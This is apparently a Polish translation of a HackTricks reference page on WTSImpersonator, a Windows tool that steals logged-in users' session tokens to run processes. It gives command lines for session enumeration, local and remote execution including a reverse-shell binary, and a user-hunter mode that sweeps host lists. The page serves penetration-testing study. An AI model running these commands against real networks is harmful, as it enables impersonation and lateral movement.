# <span class="translation-source-anchor" id="wts-impersonator"></span>Podszywacz WTS

{{#include ../../banners/hacktricks-training.md}}

**WTSImpersonator**, autorstwa Omriego Baso, korzysta z interfejsów API Windows Terminal Services udostępnianych przez nazwaną potokiem RPC `\\pipe\LSM_API_service`, aby wyliczać zalogowane sesje i uruchamiać proces z tokenem wybranego użytkownika. Obsługuje wyliczanie i wykonywanie lokalne, a także zdalne przepływy pracy oparte na usługach.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="core-functionality"></span>Podstawowe funkcje

Lokalny przepływ wykonywania używa następującej sekwencji API:<sup>[[1]](#references)[[2]](#references)</sup>

```text
WTSEnumerateSessionsA → WTSQuerySessionInformationA → WTSQueryUserToken → CreateProcessAsUserW
```

## <span class="translation-source-anchor" id="modules-and-usage"></span>Moduły i użycie

- **Wyliczanie użytkowników:** Narzędzie może wyliczać sesje na hoście lokalnym lub zdalnym.

  - Locally:
    ```bash
    .\WTSImpersonator.exe -m enum
    ```
  - Aby wykonać operację zdalnie, podaj adres IP lub nazwę hosta:
    ```bash
    .\WTSImpersonator.exe -m enum -s 192.168.40.131
    ```

- **Wykonywanie poleceń:** Moduły `exec` i `exec-remote` wymagają kontekstu usługi. Firma Microsoft informuje, że funkcja `WTSQueryUserToken` wymaga, aby wywołujący działał jako `LocalSystem` z uprawnieniem `SE_TCB_NAME`.<sup>[[2]](#references)</sup>

  - Lokalne wykonywanie poleceń:
    ```bash
    .\WTSImpersonator.exe -m exec -s 3 -c C:\Windows\System32\cmd.exe
    ```
  - PsExec może uruchomić wiersz polecenia jako `LocalSystem` na potrzeby testów:
    ```bash
    .\PsExec64.exe -accepteula -s cmd.exe
    ```

- **Zdalne wykonywanie poleceń:** Tryb zdalny tworzy usługę na komputerze docelowym w sposób podobny do PsExec, dlatego wymaga uprawnień do instalowania i uruchamiania tej usługi.<sup>[[1]](#references)</sup>

  - Example:
    ```bash
    .\WTSImpersonator.exe -m exec-remote -s 192.168.40.129 -c .\SimpleReverseShellExample.exe -sp .\WTSService.exe -id 2
    ```

- **Wyszukiwanie użytkowników:** Moduł `user-hunter` przeszukuje listę hostów w poszukiwaniu sesji wskazanego użytkownika i próbuje uruchomić podany program w tym kontekście.<sup>[[1]](#references)</sup>
  - Przykład użycia:
    ```bash
    .\WTSImpersonator.exe -m user-hunter -uh DOMAIN/USER -ipl .\IPsList.txt -c .\ExeToExecute.exe -sp .\WTServiceBinary.exe
    ```

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [OmriBaso/WTSImpersonator](https://github.com/OmriBaso/WTSImpersonator)
- [2] [Microsoft: funkcja `WTSQueryUserToken`](https://learn.microsoft.com/en-us/windows/win32/api/wtsapi32/nf-wtsapi32-wtsqueryusertoken)

{{#include ../../banners/hacktricks-training.md}}
